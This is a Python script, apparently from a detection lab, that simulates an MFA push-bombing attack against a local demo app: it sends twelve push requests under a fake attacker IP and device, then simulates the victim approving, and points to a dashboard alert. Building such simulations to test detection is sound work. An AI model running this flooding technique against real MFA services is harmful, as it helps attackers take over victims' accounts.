"""
Attack Simulation: MFA Push Bombing / MFA Fatigue
----------------------------------------------------
Simulates an attacker who already has a valid password (e.g. from a
previous breach/phishing) and spams MFA push notifications, hoping the
victim eventually taps "Approve" out of confusion or annoyance.

Run the target app first (python app/server.py), then run this:
    python attacks/push_bombing_attack.py
"""

import time
import requests
from config import TARGET_URL, VICTIM_USER

ATTACKER_IP = "203.0.113.77"
ATTACKER_DEVICE = "attacker-unknown-device"

NUM_PUSHES = 12
DELAY_SECONDS = 1.5


def run():
    print(f"[*] Starting push-bombing attack against '{VICTIM_USER}'...")
    print(f"[*] Sending {NUM_PUSHES} MFA push notifications, {DELAY_SECONDS}s apart\n")

    for i in range(NUM_PUSHES):
        r = requests.post(f"{TARGET_URL}/push/trigger", json={
            "username": VICTIM_USER,
            "sim_ip": ATTACKER_IP,
            "device_id": ATTACKER_DEVICE,
        })
        print(f"  push {i+1}/{NUM_PUSHES} sent -> {r.json()}")
        time.sleep(DELAY_SECONDS)

    print("\n[*] Simulating victim finally approving out of MFA fatigue...")
    r = requests.post(f"{TARGET_URL}/push/approve", json={
        "username": VICTIM_USER,
        "sim_ip": ATTACKER_IP,
        "device_id": ATTACKER_DEVICE,
    })
    print(f"  -> {r.json()}")
    print("\n[+] Attack complete. Check the dashboard for a MFA_PUSH_BOMBING alert.")


if __name__ == "__main__":
    run()
